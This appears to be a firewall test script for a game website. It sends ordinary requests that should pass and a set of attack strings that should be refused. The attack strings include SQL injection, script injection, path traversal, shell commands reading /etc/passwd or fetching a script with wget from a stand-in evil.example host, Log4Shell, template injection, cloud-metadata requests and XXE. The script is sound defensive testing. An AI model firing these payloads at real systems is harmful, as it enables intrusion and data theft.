"""Send attacks and normal requests to a running copy of the site, and check what the firewall refuses.

    python3 services/nginx/tests/check_firewall.py [https://localhost]

Run it after a change to the rules or an update of the image. It creates one player, and needs only
Python. The site's certificate is not checked, because a local copy signs its own.
"""

import base64
import http.client
import json
import os
import re
import ssl
import sys
import time
import uuid
from urllib.parse import quote, urlsplit

SITE = urlsplit(sys.argv[1] if len(sys.argv) > 1 else "https://localhost")
BROWSER = {
    "User-Agent": "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 Chrome/140.0 Safari/537.36",
    "Accept": "*/*",
    "Accept-Language": "fr-FR,fr;q=0.9,ar;q=0.8",
}

failures = 0


def send(method, path, body=None, headers=None):
    """Returns the status and the text of the answer."""
    headers = {**BROWSER, **(headers or {})}
    if body is not None and not isinstance(body, (str, bytes)):
        body = json.dumps(body, ensure_ascii=False).encode()
        headers.setdefault("Content-Type", "application/json")
    connection = http.client.HTTPSConnection(
        SITE.hostname, SITE.port or 443, timeout=60, context=ssl._create_unverified_context()
    )
    try:
        connection.request(method, path, body, headers)
        response = connection.getresponse()
        # The body of an open WebSocket never ends
        return response.status, "" if response.status == 101 else response.read().decode(errors="replace")
    finally:
        connection.close()


def refused(answer):
    status, text = answer
    return status in (400, 403, 405) and "The firewall" in text


def check(name, passed, answer):
    global failures
    if not passed:
        failures += 1
        print(f"FAILED  {name}: {answer[0]} {answer[1][:150]!r}")


def allowed(name, answer, status=None):
    check(f"allowed: {name}", not refused(answer) and status in (None, answer[0]), answer)


def blocked(name, answer):
    check(f"blocked: {name}", refused(answer), answer)


name = "waf" + uuid.uuid4().hex[:8]
email = f"{name}@example.com"
# Looks like several attacks at once, and is a fine password
password = "x' OR 1=1; -- <script>alert(1)</script> $(id) ../../etc/passwd"

# Normal use of the site
allowed("sign-up", send("POST", "/api/sign-up", {
    "email": email, "password": password, "first_name": "Aimen", "last_name": "Moujtahid",
    "username": name, "display_name": name + "x",
}), 201)
answer = send("POST", "/api/sign-in", {"email": email, "password": password})
allowed("sign-in", answer, 200)
if answer[0] != 200:
    sys.exit("The rest needs a signed-in player")
tokens = json.loads(answer[1])
tokens = tokens.get("tokens", tokens)
access = tokens["access"]
signed_in = {"Authorization": f"Bearer {access}", "Cookie": f"access={access}; refresh={tokens['refresh']}"}

scripts = set()
for page in ("/", "/sign-in", "/sign-up", "/game", "/tournaments", "/rankings", "/profile",
             "/profile?tab=statistics", "/friends", "/settings", f"/profile/{name}", "/friends?username=o-brien",
             "/admin/login/?next=/admin/", "/game/Tournament/1", "/match/1", "/api/schema/swagger/"):
    answer = send("GET", page, headers=signed_in)
    allowed(page, answer, 200)
    scripts.update(re.findall(r"/_next/static/[^\"\\\\? ]+\.(?:js|css)", answer[1]))
for script in sorted(scripts):
    allowed(script, send("GET", script), 200)
check("the scripts of pages with a name were found", any("%5B" in script for script in scripts), (len(scripts), ""))
allowed("page change inside the app", send("GET", "/rankings?_rsc=1abcd", headers={
    **signed_in, "RSC": "1", "Next-Url": "/game",
    "Next-Router-State-Tree": quote('["",{"children":["(app)",{"children":["game",{"children":["__PAGE__",{}]}]}]},null,null,true]'),
}), 200)
for path in ("dashboard", "profile", f"profile/{name}", "friends", "friends?scope=friends", "leaderboard", "messages",
             "notifications", "tournaments", "achievements", "game-settings", "statistics/me", "statistics/platform",
             "matches", "blocked-friends", "account/privacy", "hockey/leaderboard", "account/export"):
    method = "POST" if path == "account/export" else "GET"
    body = {"current_password": password} if method == "POST" else None
    allowed(f"/api/{path}", send(method, f"/api/{path}", body, signed_in), 200)

for text in ("I'm the best; try me!", "L'été c'est l'fun & co", "Rock & roll -- 100% me", "سلام، كيف حالك؟",
             "select your fighter (now)", "gg wp :) <3", "Union or nothing", "C'est où, d'accord?"):
    allowed(f"profile text {text!r}", send("PUT", "/api/game-settings", {"quote": text[:25], "intro": text}, signed_in), 200)
allowed("table colours", send("PUT", "/api/game-settings", {
    "game_table": {"table_color": "#161625", "ball_color": "#ffffff", "paddle_color": "#ff4655"}}, signed_in))
allowed("new password", send("PUT", "/api/game-settings", {
    "new_password": password + "!", "current_password": password}, signed_in), 200)
for text in ("o'neil", "ait-ben", "élodie", "and or not"):
    allowed(f"search for {text!r}", send("POST", "/api/user-search", {"username_search": text}, signed_in), 200)
picture = "data:image/png;base64," + base64.b64encode(os.urandom(6 * 1024 * 1024)).decode()
started = time.monotonic()
answer = send("POST", "/api/upload", {"file": picture}, signed_in)
seconds = time.monotonic() - started
# Without Cloudinary keys the route answers 502
check("allowed: picture of 6 MB", answer[0] in (201, 502), answer)
check("a picture of 6 MB is read quickly", seconds < 10, (answer[0], f"{seconds:.1f} s"))
for platform, query in (("google", "code=4%2F0AVG7fiQx-abc&scope=email+https%3A%2F%2Fwww.googleapis.com%2Fauth%2Fuserinfo.email+openid&authuser=0&prompt=consent"),
                        ("42", "code=" + "ab12" * 16), ("github", "code=0a1b2c3d4e5f")):
    allowed(f"return from {platform}", send("GET", f"/api/social/{platform}/callback?{query}"))
upgrade = {"Connection": "Upgrade", "Upgrade": "websocket", "Sec-WebSocket-Version": "13",
           "Sec-WebSocket-Key": base64.b64encode(os.urandom(16)).decode(), "Origin": f"https://{SITE.netloc}"}
for path in ("user_data?", "chat/lobby?", "pingpong/?private=false&room=&"):
    allowed(f"WebSocket {path}", send("GET", f"/ws/{path}token={access}", headers=upgrade), 101)

# The game for the terminal isn't a browser, and doesn't say where it comes from
terminal = {"User-Agent": "PongTerminal/1.0", "Accept": "application/json"}
allowed("sign-in from the terminal", send("POST", "/api/sign-in", {"email": email, "password": password + "!"}, terminal), 200)
allowed("WebSocket from the terminal", send("GET", f"/ws/pingpong/?token={access}&style=arcade", headers={
    **terminal, **{name: value for name, value in upgrade.items() if name != "Origin"}}), 101)

# Attacks
for kind, value in {
    "SQL injection": "1' OR '1'='1' -- ",
    "SQL injection with UNION": "x' UNION SELECT username, password FROM authentication_users --",
    "SQL injection with a delay": "1; SELECT pg_sleep(10)",
    "script": "<script>alert(document.cookie)</script>",
    "script in an attribute": '"><img src=x onerror=alert(1)>',
    "path traversal": "../../../../etc/passwd",
    "shell command": "; cat /etc/passwd",
    "shell command in backquotes": "`wget http://evil.example/x.sh`",
    "Log4Shell": "${jndi:ldap://evil.example/a}",
    "template injection": "{{7*7}}{{config.__class__.__init__.__globals__['os'].popen('id').read()}}",
    "server-side request": "http://169.254.169.254/latest/meta-data/",
}.items():
    blocked(f"{kind} in the address", send("GET", f"/api/leaderboard?q={quote(value)}", headers=signed_in))
    blocked(f"{kind} in JSON", send("POST", "/api/user-search", {"username_search": value}, signed_in))
    blocked(f"{kind} in a form", send("POST", "/admin/authentication/user/add/", f"username={quote(value)}&password=x", {
        "Content-Type": "application/x-www-form-urlencoded"}))
    blocked(f"{kind} next to a password", send("PUT", "/api/game-settings", {
        "intro": value, "current_password": "x"}, signed_in))
    blocked(f"{kind} next to a picture", send("POST", "/api/upload", {"file": "data:image/png;base64,AA==", "name": value}, signed_in))
    blocked(f"{kind} in a WebSocket address", send("GET", f"/ws/chat/lobby?token={access}&x={quote(value)}", headers=upgrade))
blocked("scanner", send("GET", "/", headers={"User-Agent": "sqlmap/1.8 (https://sqlmap.org)"}))
blocked("secret file", send("GET", "/.env"))
blocked("git folder", send("GET", "/.git/config"))
blocked("TRACE", send("TRACE", "/"))
blocked("XML", send("POST", "/api/user-search", '<!DOCTYPE a [<!ENTITY b SYSTEM "file:///etc/passwd">]><a>&b;</a>', {
    **signed_in, "Content-Type": "application/xml"}))
blocked("broken JSON", send("POST", "/api/user-search", '{"username_search": "a', {**signed_in, "Content-Type": "application/json"}))
answer = send("POST", "/api/user-search", {"username_search": "a" * 2_000_000}, signed_in)
check("too large", answer[0] == 413, answer)

# Guessing passwords
statuses = [send("POST", "/api/sign-in", {"email": email, "password": f"wrong-{i}"})[0] for i in range(25)]
check("guessing passwords is slowed down", 429 in statuses, (statuses, ""))

print(f"{failures} checks failed" if failures else "All checks passed")
sys.exit(bool(failures))
